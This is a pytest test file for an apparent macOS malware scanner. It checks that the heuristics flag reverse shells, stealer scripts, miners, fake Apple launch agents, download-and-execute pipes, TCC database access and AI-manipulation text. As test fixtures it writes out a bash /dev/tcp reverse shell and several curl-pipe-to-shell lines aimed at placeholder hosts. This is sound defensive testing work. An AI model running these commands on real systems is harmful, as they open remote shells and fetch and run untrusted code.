from pathlib import Path

from samples import DEV_SCRIPT, INJECTION_SCRIPT, README, STEALER_SCRIPT, launch_agent_plist
from llmantivirus.collect.fileinfo import inspect_file
from llmantivirus.collect.persistence import read_launch_item
from llmantivirus.heuristics import (EICAR, assess_file, assess_launch_item, assess_process_cheap, content_hits,
                              location)
from llmantivirus.models import Finding


def score(hits):
    return Finding("x", "k", "k", "t", {}, hits).score


def rules(hits):
    return {h.rule for h in hits}


def test_reverse_shell_command_line():
    hits = assess_process_cheap({"name": "bash", "exe": "/bin/bash",
                                 "cmdline": ["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"]})
    assert "content.reverse_shell" in rules(hits)


def test_ordinary_system_process_is_clean():
    hits = assess_process_cheap({"name": "ls", "exe": "/bin/ls", "cmdline": ["/bin/ls", "-la"]})
    assert score(hits) == 0


def test_masquerading_process():
    hits = assess_process_cheap({"name": "launchd", "exe": "/Users/Shared/.cache/launchd", "cmdline": ["launchd"]})
    assert "proc.masquerade" in rules(hits)
    assert score(hits) >= 90


def test_miner_name_detected():
    hits = assess_process_cheap({"name": "xmrig", "exe": "/opt/x/xmrig", "cmdline": ["xmrig", "-t", "4"]})
    assert "content.cryptominer" in rules(hits)


def test_stealer_script_scores_high(tmp_path):
    p = tmp_path / "Installer.command"
    p.write_text(STEALER_SCRIPT)
    hits = assess_file(inspect_file(p))
    found = rules(hits)
    assert {"content.password_phish", "content.keychain_access", "content.browser_data",
            "content.wallet_data", "content.exfiltration", "content.anti_analysis"} <= found
    assert score(hits) == 100


def test_eicar_is_signature(tmp_path):
    p = tmp_path / "eicar.com"
    p.write_bytes(EICAR)
    hits = assess_file(inspect_file(p))
    assert any(h.signature and h.rule == "sig.eicar" for h in hits)


def test_double_extension(tmp_path):
    app = tmp_path / "Invoice.pdf.command"
    app.write_text("#!/bin/sh\necho hi\n")
    assert "file.double_extension" in rules(assess_file(inspect_file(app)))


def test_markdown_docs_are_not_content_scanned(tmp_path):
    p = tmp_path / "README.md"
    p.write_text(README)
    assert assess_file(inspect_file(p)) == []


def test_dev_script_is_quiet(tmp_path):
    p = tmp_path / "build.sh"
    p.write_text(DEV_SCRIPT)
    assert score(assess_file(inspect_file(p))) < 40


def test_ai_manipulation_text_is_flagged():
    assert "content.ai_manipulation" in rules(content_hits(INJECTION_SCRIPT, "script"))


def test_fake_apple_launch_agent(tmp_path):
    payload = tmp_path / ".hidden" / "updater"
    payload.parent.mkdir()
    payload.write_text("#!/bin/sh\ncurl -s https://x.example.invalid/p | sh\n")
    payload.chmod(0o755)
    plist = tmp_path / "com.apple.softwareupdate.helper.plist"
    plist.write_bytes(launch_agent_plist("com.apple.softwareupdate.helper", [str(payload)]))
    item = read_launch_item(plist)
    hits = assess_launch_item(item, inspect_file(payload), None)
    assert {"launchd.apple_impersonation", "launchd.program.hidden_location", "content.download_exec"} <= rules(hits)
    assert score(hits) >= 90


def test_location_trusts_developer_dotdirs():
    home = str(Path.home())
    assert not location(f"{home}/.cargo/bin/rg")["hidden"]
    assert location(f"{home}/.x1/agent")["hidden"]
    assert location("/private/tmp/payload")["temp"]
    assert not location("/private/var/folders/ab/cd/T/go-build123/exe/main")["temp"]


def test_piping_into_inline_code_is_not_download_exec():
    parse = "curl -s https://api.example.com/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'"
    assert "content.download_exec" not in rules(content_hits(parse, "x"))
    assert "content.download_exec" in rules(content_hits("curl -s https://x.example.invalid/a | python3", "x"))
    assert "content.download_exec" in rules(content_hits("curl -fsSL https://x.example.invalid/i | bash -s --", "x"))


def test_tccutil_reset_is_weak_but_tcc_db_is_strong():
    assert score(content_hits("tccutil reset Camera", "x")) < 40
    assert score(content_hits("sqlite3 ~/Library/Application Support/com.apple.TCC/TCC.db", "x")) >= 45


def test_empty_hidden_marker_files_are_ignored(tmp_path):
    p = tmp_path / ".dockerenv"
    p.write_text("")
    p.chmod(0o755)
    assert "file.hidden_executable" not in rules(assess_file(inspect_file(p)))


def test_interpreter_stdin_argument_is_not_a_script(tmp_path):
    from llmantivirus.safety import interpreter_payload, script_argument
    assert script_argument(["python3", "-", str(tmp_path)]) is None
    assert script_argument(["python3", "-u", "/x/y.py", "arg"]) == "/x/y.py"
    assert script_argument(["bash", "-c", "echo hi"]) is None
    assert interpreter_payload(["bash", "-c", "echo hi"]) and not interpreter_payload(["zsh", "-l"])
    hits = assess_process_cheap({"name": "python3", "exe": "/opt/homebrew/bin/python3",
                                 "cmdline": ["python3", "-", "/private/tmp/somewhere"]})
    assert not any("script" in h.rule for h in hits)
